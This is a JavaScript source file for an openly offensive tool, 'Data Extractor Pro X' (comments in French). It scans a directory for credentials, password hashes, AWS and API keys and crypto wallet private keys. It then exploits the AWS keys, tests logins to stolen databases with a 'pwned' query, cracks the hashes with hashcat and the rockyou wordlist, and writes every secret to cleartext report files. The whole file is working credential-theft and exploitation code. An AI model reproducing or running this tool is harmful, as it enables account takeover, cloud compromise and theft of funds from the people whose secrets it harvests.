#!/usr/bin/env node
/**
 * DATA EXTRACTOR PRO X — Exploitation Active des Données Extraites
 * - Validation AWS keys + exploitation automatique
 * - Validation connexions base de données
 * - Hash cracking automatique (hashcat + john)
 * - Parsing de dumps SQL
 * - Livraison en CLAIR de TOUS les résultats
 */
const fs = require('fs');
const path = require('path');
const { execSync } = require('child_process');

class DataExtractorPro {
  constructor(config = {}) {
    this.outputDir = config.outputDir || path.join(__dirname, '..', 'output', 'extracted');
    this.clearDir = path.join(this.outputDir, 'clear');
    this.hashcatPath = config.hashcatPath || '/usr/bin/hashcat';
    this.johnPath = config.johnPath || '/usr/sbin/john';
    this.wordlistPath = config.wordlistPath || '/home/mass/pentest/wordlists/rockyou.txt';
    this.maxFileSize = config.maxFileSize || 100 * 1024 * 1024;

    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
    if (!fs.existsSync(this.clearDir)) fs.mkdirSync(this.clearDir, { recursive: true });

    // Charger sous-modules
    try { this.CredentialHarvester = require('./credential-harvester'); } catch { this.CredentialHarvester = null; }
    try { this.AWSExploiterPro = require('./aws-exploiter-pro'); } catch { this.AWSExploiterPro = null; }
    try { this.SQLiDumperPro = require('./sqli-dumper-pro'); } catch { this.SQLiDumperPro = null; }
  }

  /**
   * Extraction + Exploitation complète d'un répertoire
   */
  async extractAndExploit(targetDir, opts = {}) {
    const results = {
      target: targetDir,
      timestamp: new Date().toISOString(),
      credentials: { users: [], passwords: [], pairs: [], dbConnections: [] },
      hashes: [],
      awsKeys: [],
      apiKeys: [],
      wallets: [],
      cloudSecrets: [],
      validated: { aws: [], db: [], cracked: [] },
    };

    if (!fs.existsSync(targetDir)) return results;

    // Step 1: Walk + scan pour toutes les données
    const allFiles = this._walkDir(targetDir);
    console.log(`[EXTRACTOR-PRO] Scanning ${allFiles.length} files...`);

    for (const fp of allFiles) {
      if (fs.statSync(fp).size > this.maxFileSize) continue;
      try {
        const content = fs.readFileSync(fp, 'utf8');
        this._extractFromContent(content, fp, results);
      } catch {}
    }

    // Step 2: Déduplication
    results.credentials.users = [...new Set(results.credentials.users)];
    results.credentials.passwords = [...new Set(results.credentials.passwords)];
    results.hashes = results.hashes.filter((h, i, arr) => i === arr.findIndex(x => x.value === h.value));
    results.awsKeys = [...new Set(results.awsKeys)];

    // Step 3: AWS key validation & exploitation
    if (results.awsKeys.length > 0 && this.AWSExploiterPro && opts.exploitAWS !== false) {
      console.log(`[EXTRACTOR-PRO] Validating ${results.awsKeys.length} AWS keys...`);
      const awsExploiter = new this.AWSExploiterPro({ outputDir: path.join(this.outputDir, 'aws') });

      for (const awsKey of results.awsKeys.slice(0, 20)) {
        const parts = awsKey.split(':');
        const accessKeyId = parts[0].trim();
        const secretAccessKey = parts[1]?.trim() || null;
        const sessionToken = parts[2]?.trim() || null;

        if (accessKeyId.match(/^(AKIA|ASIA)[0-9A-Z]{16}$/)) {
          const exploit = await awsExploiter.fullExploit(accessKeyId, secretAccessKey, sessionToken);
          results.validated.aws.push(exploit);
        }
      }
    }

    // Step 4: Database connection validation
    if (results.credentials.dbConnections.length > 0 && opts.validateDB !== false) {
      console.log(`[EXTRACTOR-PRO] Validating ${results.credentials.dbConnections.length} DB connections...`);
      for (const conn of results.credentials.dbConnections.slice(0, 10)) {
        const valid = await this._validateDBConn(conn);
        if (valid) results.validated.db.push(valid);
      }
    }

    // Step 5: Hash cracking
    if (results.hashes.length > 0 && opts.crackHashes !== false) {
      console.log(`[EXTRACTOR-PRO] Cracking ${results.hashes.length} hashes...`);
      results.validated.cracked = await this._crackHashesQuick(results.hashes);
    }

    // Step 6: Generate clear report
    this._generateClearReport(results);

    return results;
  }

  _extractFromContent(content, sourceFile, results) {
    // Users
    for (const m of content.matchAll(/(?:username|user|login|email|mail)[\s:=]+["']?([^"'\s,;]{3,80})["']?/gi)) {
      if (m[1] && m[1].length > 2) results.credentials.users.push(m[1]);
    }

    // Passwords
    for (const m of content.matchAll(/(?:password|passwd|pwd|secret|pass)[\s:=]+["']?([^"'\s]{4,200})["']?/gi)) {
      if (m[1] && m[1].length >= 4) results.credentials.passwords.push(m[1]);
    }

    // User:Password pairs
    for (const m of content.matchAll(/^([\w.@+-]{3,80})[\s:]+([^\s]{4,200})$/gm)) {
      results.credentials.pairs.push({ username: m[1].trim(), password: m[2].trim(), source: sourceFile });
    }

    // DB Connections
    for (const m of content.matchAll(/(?:mysql|postgres(?:ql)?|mongodb(?:\+srv)?|redis):\/\/([^\s"'>]+)/gi)) {
      results.credentials.dbConnections.push({ uri: m[0], source: sourceFile });
    }
    for (const m of content.matchAll(/(?:DATABASE_URL|DB_URL|MONGO_URI|REDIS_URL)[\s:=]+["']?([^"'\s]+)["']?/gi)) {
      results.credentials.dbConnections.push({ uri: m[1], source: sourceFile });
    }

    // Hashes
    const hashPatterns = [
      { regex: /\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}/g, type: 'bcrypt', mode: 3200 },
      { regex: /\b[a-f0-9]{32}\b/gi, type: 'MD5', mode: 0 },
      { regex: /\b[a-f0-9]{40}\b/gi, type: 'SHA1', mode: 100 },
      { regex: /\b[a-f0-9]{64}\b/gi, type: 'SHA256', mode: 1400 },
      { regex: /\b[a-f0-9]{96}\b/gi, type: 'SHA384', mode: 10800 },
      { regex: /\b[a-f0-9]{128}\b/gi, type: 'SHA512', mode: 1700 },
      { regex: /\$argon2(id|d|i)\$/g, type: 'Argon2', mode: null },
      { regex: /\$6\$[./A-Za-z0-9]{8,86}/g, type: 'SHA512crypt', mode: 1800 },
      { regex: /\$5\$[./A-Za-z0-9]{8,43}/g, type: 'SHA256crypt', mode: 7400 },
    ];
    for (const hp of hashPatterns) {
      for (const m of content.matchAll(hp.regex)) {
        const val = m[0];
        if (val.length > 8 && !results.hashes.some(h => h.value === val)) {
          results.hashes.push({ value: val, type: hp.type, hashcatMode: hp.mode, source: sourceFile });
        }
      }
    }

    // AWS Keys
    for (const m of content.matchAll(/(AKIA|ASIA)[0-9A-Z]{16}/g)) {
      results.awsKeys.push(m[0]);
    }
    // AWS key+secret pairs
    const awsPairs = content.matchAll(/(?:AKIA|ASIA)[0-9A-Z]{16}[\s\S]{0,200}?([A-Za-z0-9\/+=]{40})/g);
    for (const m of awsPairs) {
      results.awsKeys.push(`${m[0].match(/(?:AKIA|ASIA)[0-9A-Z]{16}/)[0]}:${m[1]}`);
    }

    // API Keys
    const apiPatterns = [
      /sk-[a-zA-Z0-9]{20,}T3BlbkFJ[a-zA-Z0-9]{20,}/g,
      /sk-ant-[a-zA-Z0-9]{30,}/g,
      /(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{20,}/g,
      /(?:sk_live_|pk_live_)[0-9a-zA-Z]{24,}/g,
      /SG\.[a-zA-Z0-9_-]{22}\.[a-zA-Z0-9_-]{43}/g,
      /xox[baprs]-[A-Za-z0-9\-]+/g,
    ];
    for (const pat of apiPatterns) {
      for (const m of content.matchAll(pat)) {
        results.apiKeys.push(m[0]);
      }
    }

    // Wallets
    for (const m of content.matchAll(/\b(bc1|[13])[a-km-zA-HJ-NP-Z02-9]{25,62}\b/g)) results.wallets.push({ type: 'BTC', address: m[0] });
    for (const m of content.matchAll(/\b0x[a-fA-F0-9]{40}\b/g)) results.wallets.push({ type: 'ETH', address: m[0] });
    for (const m of content.matchAll(/[5KL][1-9A-HJ-NP-Za-km-z]{51}/g)) results.wallets.push({ type: 'BTC_WIF', key: m[0] });

    // Cloud secrets
    for (const m of content.matchAll(/AIza[0-9A-Za-z_-]{35}/g)) results.cloudSecrets.push({ type: 'GCP_API_KEY', value: m[0] });
    for (const m of content.matchAll(/dop_v1_[a-f0-9]{64}/g)) results.cloudSecrets.push({ type: 'DO_TOKEN', value: m[0] });
  }

  async _validateDBConn(conn) {
    try {
      const uri = conn.uri;
      if (uri.startsWith('mysql://')) {
        const out = execSync(`mysql -h "${uri}" -e "SELECT 1 AS pwned" 2>&1`, { timeout: 10000, encoding: 'utf8' });
        return { uri, dbType: 'mysql', access: out.includes('pwned'), output: out.slice(0, 300) };
      } else if (uri.startsWith('postgres://') || uri.startsWith('postgresql://')) {
        const out = execSync(`psql "${uri}" -c "SELECT 1 AS pwned" 2>&1`, { timeout: 10000, encoding: 'utf8' });
        return { uri, dbType: 'postgres', access: out.includes('pwned') || out.includes('1'), output: out.slice(0, 300) };
      } else if (uri.startsWith('redis://')) {
        const out = execSync(`redis-cli -u "${uri}" PING 2>&1`, { timeout: 5000, encoding: 'utf8' });
        return { uri, dbType: 'redis', access: out.includes('PONG'), output: out.slice(0, 300) };
      }
      return { uri, dbType: 'unknown', access: false };
    } catch (e) {
      return { uri: conn.uri, dbType: 'unknown', access: false, error: e.message };
    }
  }

  async _crackHashesQuick(hashes) {
    const cracked = [];
    const hashFile = path.join(this.outputDir, '.crack_hashes.txt');
    const potFile = path.join(this.outputDir, '.crack_pot.txt');

    try {
      // Write hashes to file
      let hashContent = '';
      for (const h of hashes.filter(h => h.hashcatMode)) {
        hashContent += h.value + '\n';
      }
      if (!hashContent.trim()) return cracked;
      fs.writeFileSync(hashFile, hashContent);

      // Quick hashcat — rockyou top 100000
      const cmd = `${this.hashcatPath} -m 0 -a 0 --potfile-path="${potFile}" --quiet --force -O "${hashFile}" "${this.wordlistPath}" 2>/dev/null`;
      execSync(cmd, { timeout: 300000, encoding: 'utf8', stdio: 'pipe' });

      // Read potfile
      if (fs.existsSync(potFile)) {
        const potContent = fs.readFileSync(potFile, 'utf8');
        for (const line of potContent.split('\n')) {
          const parts = line.split(':');
          if (parts.length >= 2) {
            cracked.push({ hash: parts[0], cracked: parts[parts.length - 1], method: 'hashcat' });
          }
        }
      }

      // Cleanup temp files
      try { fs.unlinkSync(hashFile); fs.unlinkSync(potFile); } catch {}
    } catch {}

    return cracked;
  }

  _generateClearReport(results) {
    const reportId = 'extract_clear_' + Date.now();
    const reportPath = path.join(this.clearDir, `${reportId}.txt`);
    const jsonPath = path.join(this.clearDir, `${reportId}.json`);

    let r = '='.repeat(80) + '\n';
    r += `  DATA EXTRACTION — RAPPORT EN CLAIR\n`;
    r += '='.repeat(80) + '\n\n';
    r += `Source:     ${results.target}\n`;
    r += `Date:       ${new Date().toISOString()}\n\n`;

    // Credentials
    r += '-'.repeat(80) + '\n';
    r += `  CREDENTIALS\n`;
    r += '-'.repeat(80) + '\n';
    r += `  Users:      ${results.credentials.users.length}\n`;
    r += `  Passwords:  ${results.credentials.passwords.length}\n`;
    r += `  Pairs:      ${results.credentials.pairs.length}\n`;

    if (results.credentials.pairs.length > 0) {
      r += `\n  USER:PASSWORD (EN CLAIR):\n`;
      for (const p of results.credentials.pairs.slice(0, 50)) {
        r += `  🔑 ${p.username}:${p.password}  → ${p.source}\n`;
      }
    }

    // Users
    if (results.credentials.users.length > 0 && results.credentials.users.length <= 100) {
      r += `\n  USERS:\n`;
      for (const u of results.credentials.users.slice(0, 100)) r += `  👤 ${u}\n`;
    }

    // Passwords
    if (results.credentials.passwords.length > 0 && results.credentials.passwords.length <= 200) {
      r += `\n  PASSWORDS:\n`;
      for (const p of results.credentials.passwords.slice(0, 200)) r += `  🔒 ${p}\n`;
    }

    // Hashes
    r += `\n` + '-'.repeat(80) + '\n';
    r += `  HASHES (${results.hashes.length})\n`;
    r += '-'.repeat(80) + '\n';
    for (const h of results.hashes.slice(0, 100)) {
      r += `  ${h.type}: ${h.value.slice(0, 80)}  → ${h.source}\n`;
      if (h.hashcatMode) r += `    hashcat -m ${h.hashcatMode} hash.txt rockyou.txt\n`;
    }

    // Validated DB
    if (results.validated.db.length > 0) {
      r += `\n` + '-'.repeat(80) + '\n';
      r += `  BASES DE DONNÉES ACCESSIBLES (${results.validated.db.length})\n`;
      r += '-'.repeat(80) + '\n';
      for (const db of results.validated.db) {
        r += `  ${db.access ? '✅' : '❌'} ${db.dbType}: ${db.uri.slice(0, 100)}\n`;
      }
    }

    // Cracked hashes
    if (results.validated.cracked.length > 0) {
      r += `\n` + '-'.repeat(80) + '\n';
      r += `  HASHES CRACKÉS (${results.validated.cracked.length})\n`;
      r += '-'.repeat(80) + '\n';
      for (const c of results.validated.cracked) {
        r += `  💥 ${c.hash.slice(0, 30)}... → ${c.cracked}\n`;
      }
    }

    // AWS
    if (results.awsKeys.length > 0) {
      r += `\n` + '-'.repeat(80) + '\n';
      r += `  AWS KEYS TROUVÉES (${results.awsKeys.length})\n`;
      r += '-'.repeat(80) + '\n';
      for (const k of results.awsKeys.slice(0, 30)) r += `  ☁️ ${k.slice(0, 100)}\n`;
    }

    if (results.validated.aws.length > 0) {
      r += `\n  VALIDATION AWS:\n`;
      for (const aws of results.validated.aws) {
        if (aws.validation?.valid) {
          r += `  ✅ ${aws.validation.accountId} | ${aws.validation.userId} | ${aws.validation.arn}\n`;
        }
      }
    }

    // API Keys
    if (results.apiKeys.length > 0) {
      r += `\n` + '-'.repeat(80) + '\n';
      r += `  API KEYS (${results.apiKeys.length})\n`;
      r += '-'.repeat(80) + '\n';
      for (const k of results.apiKeys.slice(0, 30)) r += `  🎫 ${k.slice(0, 80)}\n`;
    }

    // Wallets
    if (results.wallets.length > 0) {
      r += `\n` + '-'.repeat(80) + '\n';
      r += `  WALLETS (${results.wallets.length})\n`;
      r += '-'.repeat(80) + '\n';
      for (const w of results.wallets.slice(0, 30)) r += `  💰 ${w.type}: ${w.address || w.key}\n`;
    }

    // Write
    fs.writeFileSync(reportPath, r);
    fs.writeFileSync(jsonPath, JSON.stringify(results, null, 2));

    // Write credentials-only file
    if (results.credentials.pairs.length > 0) {
      const credsPath = path.join(this.clearDir, `${reportId}_creds.txt`);
      let ct = '';
      for (const p of results.credentials.pairs) ct += `${p.username}:${p.password}\n`;
      fs.writeFileSync(credsPath, ct);
    }

    // Write cracked hashes
    if (results.validated.cracked.length > 0) {
      const crackedPath = path.join(this.clearDir, `${reportId}_cracked.txt`);
      let ct = '';
      for (const c of results.validated.cracked) ct += `${c.hash}:${c.cracked}\n`;
      fs.writeFileSync(crackedPath, ct);
    }

    return { reportPath, jsonPath };
  }

  _walkDir(dir) {
    let results = [];
    try {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const fp = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          if (entry.name === 'node_modules' || entry.name === '.git') continue;
          results = results.concat(this._walkDir(fp));
        } else {
          results.push(fp);
        }
      }
    } catch {}
    return results;
  }
}

module.exports = DataExtractorPro;
